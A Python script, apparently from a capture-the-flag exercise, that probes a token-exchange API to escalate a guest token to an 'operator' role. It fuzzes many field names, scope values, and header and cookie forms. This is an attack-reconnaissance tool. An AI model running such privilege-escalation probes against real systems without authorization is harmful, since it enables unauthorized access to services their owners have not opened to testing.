#!/usr/bin/env python3
"""Second-pass probe of /api/token/exchange: schema discovery with scope/role-style fields,
alone and combined with a valid guest token; also header/cookie token forms."""
import sys, json, time, urllib.request, urllib.error
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def req(method, path, obj=None, headers=None, raw=None):
    h = {"user-agent": gw.UA}
    data = raw
    if obj is not None:
        data = json.dumps(obj).encode(); h["content-type"] = "application/json"
    if headers: h.update(headers)
    r = urllib.request.Request(gw.BASE + path, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()

def main():
    st, hd, b = req("POST", "/api/session", {})
    tok = json.loads(b)["guest_token"]
    print("guest token:", tok, flush=True)
    time.sleep(1.0)

    fields = ["scope", "access", "level", "audience", "aud", "resource", "target", "requested_scope",
              "want", "type", "token_type", "channel", "as", "grant", "privilege", "mode", "operator",
              "op", "role", "typ", "requested_role", "requested_type", "token_use", "use", "purpose",
              "capability", "permissions", "dest", "destination", "to", "upgrade", "elevate"]
    seen = {}
    n = 0
    for f in fields:
        body = {"guest_token": tok, f: "operator"}
        st, hd, b = req("POST", "/api/token/exchange", body)
        n += 1
        key = (st, b[:200])
        if st != 400 or b.strip() != b'{"error":"bad request"}':
            print("DIFF", json.dumps(body), "=>", st, b[:400], flush=True)
        else:
            seen.setdefault("400", []).append(f)
        time.sleep(1.0)

    print("with guest_token all 400:", len(seen.get("400", [])), flush=True)

    # alone (no guest_token)
    for f in ["scope", "access", "level", "typ", "role", "type", "token_type", "operator"]:
        for val in ["operator", "oa", True]:
            body = {f: val}
            st, hd, b = req("POST", "/api/token/exchange", body)
            n += 1
            if st != 400 or b.strip() != b'{"error":"bad request"}':
                print("DIFF-alone", json.dumps(body), "=>", st, b[:400], flush=True)
            time.sleep(1.0)

    # scope value variants with guest_token
    for val in ["operator:read", "operator_access", "oa", "ops", "admin", "operator.write", "operator read",
                "blackbox:operator", "urn:blackbox:operator"]:
        body = {"guest_token": tok, "scope": val}
        st, hd, b = req("POST", "/api/token/exchange", body)
        n += 1
        if st != 400 or b.strip() != b'{"error":"bad request"}':
            print("DIFF-scope", json.dumps(body), "=>", st, b[:400], flush=True)
        time.sleep(1.0)

    # header / cookie token forms
    forms = [
        ("Authorization Bearer", {"Authorization": "Bearer " + tok}, {}),
        ("X-Guest-Token", {"X-Guest-Token": tok}, {}),
        ("X-Token", {"X-Token": tok}, {}),
        ("X-Auth-Token", {"X-Auth-Token": tok}, {}),
        ("X-Access-Token", {"X-Access-Token": tok}, {}),
        ("Cookie guest_token", {"Cookie": "guest_token=" + tok}, {}),
        ("Cookie token", {"Cookie": "token=" + tok}, {}),
        ("X-Operator-Token", {"X-Operator-Token": tok}, {}),
    ]
    for tag, hdrs, body in forms:
        st, hd, b = req("POST", "/api/token/exchange", body, headers=hdrs)
        n += 1
        print("HDR", tag, "=>", st, b[:300], flush=True)
        time.sleep(1.0)

    # exact token as string body
    st, hd, b = req("POST", "/api/token/exchange", None,
                    headers={"content-type": "application/json"}, raw=json.dumps(tok).encode())
    n += 1
    print("RAW-string-body =>", st, b[:300], flush=True)
    time.sleep(1.0)
    print("DONE n=", n, flush=True)

if __name__ == '__main__':
    main()
